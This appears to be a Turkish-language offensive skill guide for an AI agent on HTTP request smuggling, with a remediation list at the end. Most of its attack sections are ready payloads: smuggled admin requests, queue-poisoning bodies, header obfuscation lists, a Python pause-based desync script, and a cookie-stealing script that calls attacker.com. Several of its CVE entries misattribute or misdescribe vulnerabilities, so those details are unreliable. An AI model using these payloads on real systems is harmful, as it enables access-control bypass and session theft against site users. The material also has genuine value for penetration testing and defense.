---
name: offensive-request-smuggling
description: "offensive-request-smuggling yetenek ve analiz rehberi."
---
## Tam Metodoloji

# HTTP Request Smuggling

## Mekanizmalar

HTTP Request Smuggling, ön uç ve arka uç sunucuların HTTP isteklerini farklı yorumlamasından kaynaklanan, HTTP istek işleme zincirinde senkron kaybına (desync) yol açan bir güvenlik açığıdır. Bu senkron kaybı, saldırganın arka uç sunucuya istek "smuggle" etmesine; böylece güvenlik kontrollerini atlatmasına veya diğer kullanıcıların isteklerinin nasıl işlendiğini manipüle etmesine olanak tanır.

```mermaid
graph TD
    A[Client] -->|HTTP Request| B[Front-end Server]
    B -->|Interpreted Request| C[Back-end Server]
    B -->|Different Interpretation| D[Desynchronization]
    D -->|Smuggled Request| C
    D -->|Security Bypass| E[Unauthorized Access]
    D -->|Queue Poisoning| F[Response Hijacking]
```

Request smuggling güvenlik açıkları, sunucuların HTTP mesajlarını ayrıştırma ve yorumlama arasındaki tutarsızlıklardan doğar; özellikle şu konularda:

- **Transfer-Encoding (TE) başlığı**: Chunked kodlamayı belirtir
- **Content-Length (CL) başlığı**: Mesaj gövdesinin uzunluğunu belirler
- **Başlık ayrıştırma**: Boşluk, satır sonu ve hatalı biçimli başlıkların farklı işlenmesi

Sık görülen senkron kaybı senaryoları:

- **CL.TE**: Ön uç Content-Length kullanır, arka uç Transfer-Encoding kullanır
- **TE.CL**: Ön uç Transfer-Encoding kullanır, arka uç Content-Length kullanır
- **TE.TE**: Her iki sunucu da Transfer-Encoding kullanır ama uç durumları farklı işler

HTTP/2/3'e özgü senkron kaybı varyantları:

- H2.CL / H2.TE: HTTP/2 gövde uzunluğu sinyali ile HTTP/1 arka uçlar arasındaki çatışmalar (downgrade sırasında).
- H2C Upgrade: Düz metin HTTP/2 (h2c) yükseltme yollarının aracılar tarafından hatalı işlenmesi.
- Authority/Host Karışması: `:authority` ile `Host` normalizasyonundaki tutarsızlıklar (CDN ortamında).

```mermaid
graph LR
    subgraph "CL.TE Attack"
        A1[Client] -->|"POST / HTTP/1.1<br>Content-Length: 30<br>Transfer-Encoding: chunked<br><br>0<br><br>GET /admin HTTP/1.1<br>X-Ignore:"| B1[Front-end]
        B1 -->|"Uses Content-Length: 30<br>Sees one complete request"| C1[Back-end]
        C1 -->|"Uses Transfer-Encoding<br>Sees two requests:<br>1. POST /<br>2. GET /admin"| D1[Smuggled Request Processed]
    end
```

Modern çeşitler:

- **H2.HTTP/1**: HTTP/2 → HTTP/1 downgrade'lerinden kaynaklanan tutarsızlıklar
- **HTTP/1.H2**: HTTP/1 → HTTP/2 geçişlerindeki farklı yorumlar
- **Zamanlama temelli**: Bağlantı yönetimindeki zaman farklarının istismarı
- **Metot temelli**: HTTP metotlarının farklı yorumlanması
- **Başlık temelli**: Sunucular arasında tutarsız başlık ayrıştırma

## Hunt

### Savunmasız Uygulamaların Tespiti

#### Mimari Keşif (Reconnaissance)

- Proxy'ler, yük dengeleyiciler veya CDN'ler içeren çok sunuculu mimarileri ara
- Nginx, HAProxy, Varnish veya Amazon ALB/CloudFront kullanan sistemleri tespit et
- HTTP/2 desteği ile HTTP/1 arka uç uyumluluğunu kontrol et

#### Temel Tespit Testleri

1. CL.TE Güvenlik Açığı Tespiti (Zaman Gecikmesi Örneği):

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Transfer-Encoding: chunked
   Content-Length: 4

   1
   A
   X
   ```

   Bu isteği gönder, ardından normal bir istek gönder. Normal istek zaman gecikmesi yaşıyorsa CL.TE bulunabilir.

2. TE.CL Güvenlik Açığı Tespiti (Zaman Gecikmesi Örneği):

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Transfer-Encoding: chunked
   Content-Length: 6

   0

   X
   ```

   Bu isteği gönder, ardından normal bir istek gönder. Normal istek zaman gecikmesi yaşıyorsa TE.CL bulunabilir.

3. CL.TE Doğrulaması (Örnek):

   ```http
   POST / HTTP/1.1
   Host: your-lab-id.web-security-academy.net
   Connection: keep-alive
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 6
   Transfer-Encoding: chunked

   0

   G
   ```

   İki kez gönder. İkinci yanıt, `GPOST` gibi tanınmayan bir metot belirterek "Yöntem tanınmadı" ifadesini içerebilir.

4. TE.CL Doğrulaması (Örnek):
   (Burp'un "Update Content-Length" seçeneğinin işaretsiz olduğundan emin ol)

   ```http
   POST / HTTP/1.1
   Host: your-lab-id.web-security-academy.net
   Content-Type: application/x-www-form-urlencoded
   Content-length: 4
   Transfer-Encoding: chunked

   5c
   GPOST / HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 15

   x=1
   0


   ```

   İki kez gönder. İkinci istek, smuggle edilmiş `GPOST`'un etkisini göstermelidir.

5. TE.TE Senkron Kaybı Tespiti (Gizleme Örneği):
   (Burp'un "Update Content-Length" seçeneğinin işaretsiz olduğundan emin ol)

   ```http
   POST / HTTP/1.1
   Host: your-lab-id.web-security-academy.net
   Content-Type: application/x-www-form-urlencoded
   Content-length: 4
   Transfer-Encoding: chunked
   Transfer-encoding: cow

   5c
   GPOST / HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 15

   x=1
   0


   ```

   İki kez gönder. İkinci istek, smuggle edilmiş `GPOST`'un etkisini göstermelidir; bu, bir sunucunun gizlenmiş `Transfer-encoding: cow` başlığını yok saydığını doğrular.

#### İleri Düzey Tespit Teknikleri

- **Farklılık Testi (Differential Testing)**: Yanıt zamanlama farklarını gözle
- **Zaman Gecikmeleri**: Kuyruk araya girmesini tespit etmek için istekler arasına yapay bekleme ekle
- **Gizleme Testi**: Çeşitli gizleme tekniklerini dene:
  ```http
  Transfer-Encoding: xchunked
  Transfer-Encoding: chunked
  Transfer-Encoding : chunked
  Transfer-Encoding: chunked
  Transfer-Encoding: identity, chunked
  ```

  - HTTP/2'ye Özgü: Yinelenen `content-length` başlıkları, karışık/hatalı biçimli pseudo-header'lar, anormal stream reset'ler, başlık/continuation frame bölme.

### Test Metodolojisi

```mermaid
flowchart TD
    A[Initial Assessment] --> B{Vulnerability Detected?}
    B -->|Yes| C[Confirmation Testing]
    B -->|No| D[Try Advanced Techniques]
    D --> B
    C --> E{Confirmed?}
    E -->|Yes| F[Targeted Testing]
    E -->|No| D
    F --> G[Documentation & Exploitation]

    subgraph "Initial Assessment"
        A1[Test CL.TE Payloads]
        A2[Test TE.CL Payloads]
        A3[Check Header Obfuscation]
    end

    subgraph "Confirmation Testing"
        C1[Send Request with Clear Response]
        C2[Test Queue Poisoning]
        C3[Check Status Code Anomalies]
    end

    subgraph "Targeted Testing"
        F1[Test HTTP/2 Downgrade]
        F2[Check Header Oversizing]
        F3[Test Method Handling]
    end
```

1. **İlk Değerlendirme**:
   - Standart CL.TE ve TE.CL payload'larını test et
   - Başlık gizleme tekniklerini dene
   - Zamanlama tutarsızlıklarını kontrol et

2. **Doğrulama Testi**:
   - Farklı bir yanıt tetiklemesi gereken bir smuggle edilmiş istek gönder
   - Sonraki istekleri etkileyerek istek kuyruğu zehirlemesini test et
   - Yanıt durum kodu anomalilerini ara

3. **Hedefli Test**:
   - HTTP/2 downgrade senaryalarını test et
   - Başlık büyütme (header oversizing) güvenlik açıklarını kontrol et
   - Metot özgü işleme farklarını test et

## Güvenlik Açıkları

### Yaygın HTTP Request Smuggling Senaryoları

```mermaid
mindmap
  root((HTTP Request Smuggling))
    Security Control Bypass
      WAF Bypass
      Access Control Evasion
      Authentication Bypass
    Request/Response Queue Poisoning
      Request Hijacking
      Response Queue Poisoning
      Cache Poisoning
    Server-Specific Vulnerabilities
      Nginx-Specific
      Apache-Specific
      NodeJS-Specific
    Impact
      Session Hijacking
      Data Exposure
      XSS Injection
      Cache Poisoning
      Network Scanning
      Account Takeover
```

#### Güvenlik Kontrolü Atlatma

- Web Application Firewall (WAF) Atlatma: Zararlı içeriği WAF denetiminden geçirerek smuggling
- Erişim Kontrol Atlatma: Yetkilendirilmiş görünen istekleri smuggle ederek kısıtlı kaynaklara erişim
- Kimlik Doğrulama Atlatma: Kimlik doğrulama akışlarını request smuggling ile manipüle etme

#### İstek/Yanıt Kuyruk Zehirleme

- İstek Ele Geçirme (Hijacking): Başka bir kullanıcının, çerez veya kimlik doğrulama token'ları dahil, istek parçalarını yakalama
- Yanıt Kuyruk Zehirleme: Kullanıcılara yanlış yanıtların gönderilmesine neden olma
- Önbellek Zehirleme: Çok sayıda kullanıcıya hizmet veren önbelleklere zararlı içerik enjekte etme

#### Sunucuya Özgü Güvenlik Açıkları

- Nginx'e Özgü: Alt çizgi önekli başlıklarda tutarsız `Transfer-Encoding` işleme
- Apache'ye Özgü: Chunked kodlama ayrıştırıcısının farklı davranışı
- NodeJS'e Özgü: Çoklu başlıklarda özgün başlık ayrıştırma davranışı

### Etki Örnekleri

- Oturum Ele Geçirme (Session Hijacking): Request smuggling yoluyla kullanıcı oturum çerezlerini çalma
- Hassas Veri İfşası: İç kaynaklara istek smuggle ederek veri ifşası
- Cross-Site Scripting (XSS): Diğer kullanıcılara gidecek yanıtlara zararlı script enjekte etme
- HTTP Önbellek Zehirleme: Birden çok kullanıcının gördüğü önbellek yanıtlarını zehirleme
- İç Ağ Taraması: SSRF benzeri tarama için request smuggling kullanımı
- Hesap Ele Geçirme: Kullanıcı kimlik bilgilerini değiştirmek için istek smuggle etme

## Metodolojiler

### Araçlar

- Burp Suite Professional: HTTP Request Smuggler uzantısı ([_PortSwigger BApp Store_](https://portswigger.net/bappstore/aaaa60ef945341e8a450217a54a11646))
- smuggler.py: `python3 smuggler.py -u <URL>` ([_defparam/smuggler_](https://github.com/defparam/smuggler), [_anshumanpattnaik/http-request-smuggling_](https://github.com/anshumanpattnaik/http-request-smuggling))
- tiscripts: Smuggling kontrolleri dahil betik koleksiyonu ([_defparam/tiscripts_](https://github.com/defparam/tiscripts))
- h2csmuggler: `go run ./cmd/h2csmuggler check https://target.com/ http://localhost` ([_assetnote/h2csmuggler_](https://github.com/assetnote/h2csmuggler), [_BishopFox/h2csmuggler_](https://github.com/BishopFox/h2csmuggler) HTTP/2 için)
- Turbo Intruder: Burp Suite'te gelişmiş/özelleştirilmiş request smuggling teknikleri için.
- Param Miner: Zafiyet barındırabilecek gizli saldırı yüzeylerini tespit etmek için.
- h2spec / h3spec: HTTP/2 ve HTTP/3 uygulamaları için uyumluluk (conformance) testi.

### Test Teknikleri

#### Temel Request Smuggling Test Kalıpları

1. **CL.TE Kalıbı**:

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Content-Length: 39
   Transfer-Encoding: chunked

   0

   GET /admin HTTP/1.1
   Host: vulnerable-website.com
   ```

2. **TE.CL Kalıbı**:

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Content-Length: 4
   Transfer-Encoding: chunked

   5c
   GPOST / HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 15

   x=1
   0

   ```

3. **HTTP/2 Downgrade Kalıbı**:

   ```http
   :method: POST
   :path: /
   :authority: vulnerable-website.com
   content-length: 0
   content-length: 44

   GET /admin HTTP/1.1
   Host: vulnerable-website.com
   ```

4. **H2C Upgrade Smuggling Kalıbı**:

```
GET / HTTP/1.1
Host: vulnerable-website.com
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__

GET /admin HTTP/1.1
Host: vulnerable-website.com
```

#### İleri Düzey İstismar Teknikleri

1. **İstek Ele Geçirme (Request Hijacking)**:

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Content-Length: 50
   Transfer-Encoding: chunked

   0

   GET / HTTP/1.1
   Host: vulnerable-website.com
   ```

2. **Yanıt Kuyruk Zehirleme**:

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Content-Length: 146
   Transfer-Encoding: chunked

   0

   HTTP/1.1 200 OK
   Content-Type: text/html
   Content-Length: 30

   <html>Fake Response</html>
   ```

3. **WebSocket Ele Geçirme**:

   ```http
   POST / HTTP/1.1
   Host: vulnerable-website.com
   Content-Length: 65
   Transfer-Encoding: chunked

   0

   GET /socket HTTP/1.1
   Upgrade: websocket
   Connection: Upgrade
   ```

### Savunma Testi

1. **Yama Etkinliğini Test Etme**:
   - Yamalar sonrası çeşitli gizleme teknikleriyle yeniden test et
   - Eksik düzeltmeleri veya geçici çözümleri (workaround) kontrol et

2. **Başlık Varyasyonları**:

   ```
   Transfer-Encoding: chunked
   transfer-encoding: chunked
   Transfer-Encoding:chunked
   Transfer-Encoding: identity,chunked
   Transfer-Encoding: identity, chunked
   ```

3. **Chunk Boyut Manipülasyonu**:

   ```
   1\r\n
   A\r\n
   0\r\n
   \r\n
   ```

4. **HTTP/2 Katı Denetimleri**:

- Tek ve tutarlı bir gövde uzunluğu sinyali dayat; yinelenen/hatalı biçimli pseudo-header'ları reddet.
- Kenar katmanında h2c yükseltmelerini kapat veya sıkıca kontrol et.

### Gerçek Dünya İstismar Akışı

```mermaid
sequenceDiagram
    participant A as Attacker
    participant F as Front-end Server
    participant B as Back-end Server
    participant V as Victim

    A->>F: 1. Send Smuggling Payload
    F->>B: 2. First Request (Front-end interpretation)
    Note over F,B: Desynchronization Occurs
    A->>F: 3. Send Normal Request
    F->>B: 4. Second Request gets appended to smuggled content
    V->>F: 5. Victim sends innocent request
    F->>B: 6. Victim's request gets processed with attacker's content
    B->>F: 7. Modified response based on smuggled content
    F->>V: 8. Victim receives unexpected/malicious response
```

1. **Senkron Kaybı Güvenlik Açığını Tespit Et**:
   - CL.TE, TE.CL, TE.TE kalıplarını test et
   - Zaman gecikmesi gözlemleriyle doğrula

2. **Saldırı Vektörünü Kur**:
   - En güvenilir senkron kaybı yöntemini belirle
   - Hedef için en iyi gizleme tekniğini tespit et

3. **İstismar Payload'ını Hazırla**:
   - Başka bir isteği smuggle eden bir istek oluştur
   - Hedef fonksiyonu veya hassas bilgi ifşasını belirle

4. **Çalıştır ve Doğrula**:
   - Smuggle edilmiş isteği gönder
   - Sonraki yanıtlar üzerindeki etkileri gözle

5. **Etkiyi Belgele**:
   - Gerçek güvenlik sonuçlarını göster
   - Güvenlik açığının kullanıcıları nasıl etkileyebileceğini göster

### Modern Senkron Kaybı Çeşitleri

#### HTTP/3 Senkron Kaybı

HTTP/3, HTTP/3 ile HTTP/1.1 arasında çeviri yapan proxy'lerde yeni senkron kaybı fırsatları yaratan QUIC taşıma katmanını kullanır:

**HTTP/3 → HTTP/1.1 Çevirisi:**

```
# HTTP/3 request with duplicate headers
:method: POST
:path: /api/endpoint
:authority: target.com
content-length: 10
content-length: 50

# Backend may use different content-length value
```

**HTTP/3'u Test Etme:**

```bash
# Using curl with HTTP/3
curl --http3 https://target.com/endpoint -v

# Check Alt-Svc header indicating HTTP/3 support
curl -I https://target.com | grep -i alt-svc
```

**QUIC Stream Manipülasyonu:**

- Tek bağlantıdaki çoklu stream'ler tutarsız işlenebilir
- Stream reset'ler arka uç kuyruğunda kısmi veri bırakabilir
- Uygulamalar arası QPACK başlık sıkıştırma farkları

#### İstemci Tarafında Senkron Kaybı (Client-Side Desync, CSD)

CSD, tarayıcı davranışını istismar ederek tarayıcının kendi bağlantı havuzunu zehirler; aynı istemcinin sonraki isteklerini etkiler.

**Mekanizma:**

1. Saldırgan, tarayıcının önbelleğine aldığı bir yanıt hazırlar
2. Yanıt, smuggle edilmiş bir istek içerir
3. Kurbanın sonraki isteği zehirli yanıta düşer

**Örnek CSD Saldırısı:**

```http
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable.com
Content-Length: 10

x=
GET /static/innocent.js HTTP/1.1
Host: vulnerable.com
```

**Tarayıcı şunu alır:**

```http
HTTP/1.1 200 OK
Content-Length: 100

<script>
  // Malicious JavaScript injected into cached response
  document.location='http://attacker.com/steal?cookie='+document.cookie;
</script>
```

**CSD İçin Test:**

1. Smuggling payload'ı gönder
2. Aynı siteyi yeni bir sekmede aç
3. Sonraki isteğin smuggle edilmiş yanıtı alıp almadığına bak
4. Cache hit belirtisi olarak `Age` veya `X-Cache` başlıklarını kontrol et

**Yüksek Değerli Hedefler:**

- JavaScript dosyaları (önbelleğe alınır ve çalıştırılır)
- CSS dosyaları (background-image ile sızdırma için)
- JSON API yanıtları (uygulama durumunu manipüle etme)

#### WebSocket Senkron Kaybı

WebSocket yükseltme (upgrade) süreci request smuggling'e açıktır:

**WebSocket Upgrade Smuggling:**

```http
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 200
Transfer-Encoding: chunked

0

GET /chat HTTP/1.1
Host: vulnerable.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: attacker-injection

```

**WebSocket Kurulumundan Sonra Smuggling:**

```http
# Send via established WebSocket connection
GET /admin HTTP/1.1
Host: vulnerable.com
Cookie: admin_session=stolen_token
```

**WebSocket Frame Manipülasyonu:**

- Upgrade sırasında zararlı frame enjekte et
- Frame parçalanma işlemindeki farklılıkları istismar et
- Farklı ayrıştırma davranışı gösterebilecek WebSocket proxy'lerini hedefle (nginx, HAProxy)

**Test Adımları:**

1. Smuggling payload ile WebSocket upgrade başlat
2. Arka ucun smuggle edilmiş HTTP isteğini işleyip işlemediğini izle
3. Enjekte edilmiş içerik için WebSocket frame'lerini kontrol et
4. Birden çok eşzamanlı upgrade isteğini test et

#### CONNECT Üzerinden İstek Tünelleme

CONNECT metodu request smuggling için istismar edilebilir:

```http
CONNECT internal.service:80 HTTP/1.1
Host: vulnerable-proxy.com

GET /admin HTTP/1.1
Host: internal.service
Authorization: Bearer stolen_token
```

**Test:**

1. Proxy'ye CONNECT isteği gönder
2. CONNECT gövdesine smuggle edilmiş isteği ekle
3. Proxy'nin iç servise iletip iletmediğini kontrol et

#### Bekleme Temelli Senkron Kaybı (Pause-Based Desync)

TCP akış kontrolünü ve zamanlamayı istismar eder:

```python
import socket
import time

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('vulnerable.com', 80))

# Send headers slowly
s.send(b'POST / HTTP/1.1\r\n')
time.sleep(2)
s.send(b'Host: vulnerable.com\r\n')
time.sleep(2)
s.send(b'Content-Length: 50\r\n')
s.send(b'Transfer-Encoding: chunked\r\n\r\n')

# Send smuggled request
s.send(b'0\r\n\r\nGET /admin HTTP/1.1\r\n')
s.send(b'Host: vulnerable.com\r\n\r\n')
```

#### Başlık Büyütme (Header Oversizing)

Maksimum başlık boyutlarındaki farklılıkları istismar eder:

```http
POST / HTTP/1.1
Host: vulnerable.com
X-Padding: AAAA[... 8KB of data ...]
Content-Length: 100
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
```

Ön uç, arka uçtan büyük başlıklar kabul edebiliyorsa, arka uç kesme noktasından sonraki başlıkları kaçırabilir.

### Tespit Atlatma Teknikleri (İleri Düzey)

**Başlık Adı Gizleme:**

```http
Transfer-Encoding : chunked          # Space before colon
Transfer-Encoding\t: chunked         # Tab
Transfer\rEncoding: chunked          # Carriage return
Transfer\x00Encoding: chunked        # Null byte (rare)
Transfer\x0bEncoding: chunked        # Vertical tab
```

**Çoklu Content-Length Varyasyonları:**

```http
Content-Length: 10
Content-Length: 20
Content-length: 30           # Case variation
CONTENT-LENGTH: 40           # Uppercase
Content-Length : 50          # Space before colon
```

**HTTP/2 Pseudo-Header Smuggling:**

```http
:method: POST
:path: /
:authority: target.com
:method: GET                  # Duplicate pseudo-header
content-length: 0
content-length: 50            # Duplicate content-length
```

**Transfer-Encoding Değer Kirliliği:**

```http
Transfer-Encoding: chunked, identity
Transfer-Encoding: identity, chunked
Transfer-Encoding: chunked;q=1
Transfer-Encoding: chunked\x20\x20
Transfer-Encoding: chunked\x0d\x0a
```

### Gerçek Dünya CVE'leri

1. **CVE-2023-45853 - MiniZinc HTTP Parser**:
   - Transfer-Encoding işleme yoluyla request smuggling
   - Etki: Smuggle edilmiş isteklerle RCE

2. **CVE-2023-38545 - curl SOCKS5 Heap Overflow**:
   - Smuggling'i mümkün kılan bağlantı yeniden kullanımıyla ilgili
   - Etki: Belirli yapılandırmalarda RCE

3. **CVE-2022-31629 - PHP HTTP Yanıt Bölme (Response Splitting)**:
   - Smuggling saldırılarına izin veren yanıt bölme
   - Etki: XSS ve önbellek zehirleme

4. **CVE-2021-41773 - Apache HTTP Server Path Traversal**:
   - Request smuggling ile zincirlenebilir
   - Etki: CGI script erişimi üzerinden RCE

5. **CVE-2020-11724 - Varnish Cache HTTP/2 Senkron Kaybı**:
   - HTTP/2 → HTTP/1.1 downgrade senkron kaybı
   - Etki: Önbellek zehirleme ve request smuggling

## Düzeltme Önerileri

- **Tutarlı İstek Ayrıştırma**: Tüm sunucularda tutarlı ayrıştırma kuralları dayat
- **HTTP/2 İzolasyonu**: Olabildiğince HTTP/2 ile HTTP/1.1 arasında çeviri yapma
- **Başlık Doğrulama**: Katı başlık doğrulaması uygula
- **Bağlantı Sıfırlamaları**: Her isteğin ardından, mümkün olduğunda bağlantıyı resetle
- **WAF Kuralları**: WAF'i request smuggling denemelerini tespit edecek şekilde yapılandır
- **Content-Length Doğrulama**: Content-Length'ın gerçek içerikle eşleştiğinden emin ol
- **Chunked Kodlama Doğrulama**: Doğru chunked kodlama ayrıştırması uygula
- **Düzenli Güvenlik Testi**: Request smuggling'e özgü güvenlik testlerini periyodik uygula
- **Birleşik Ayrıştırıcı (Unified Parser)**: Ön ve arka uç katmanlarında tek bir RFC uyumlu ayrıştırma kütüphanesi kullan; `Host`/`:authority`'yi normalize et
- **Gateway sertleştirme**: Hop-by-hop/yinelenen başlıkları şeritle; `chunked` dışındaki TE değerlerini kapat; tek mesaj çerçeveleme sinyali dayat
- **HTTP/3 kontrolleri**: QUIC uygulamasının akış yönetimi ve başlık sıkıştırmayı doğru işlediğinden emin ol
- **WebSocket güvenliği**: WebSocket upgrade isteklerini doğrula; `Sec-WebSocket-*` başlıklarını temizle; eşzamanlı upgrade sayısını sınırla
- **CSD önleme**: Hassas yanıtlarda `Connection: close` ayarla; yalnızca HTTP/2 kullan; sıkı önbellek kontrolleri uygula
- **İzleme**: Anormal başlık örüntülerini logla; çoklu Content-Length veya Transfer-Encoding başlıklarında alarm kur; bağlantı yeniden kullanım metriklerini takip et

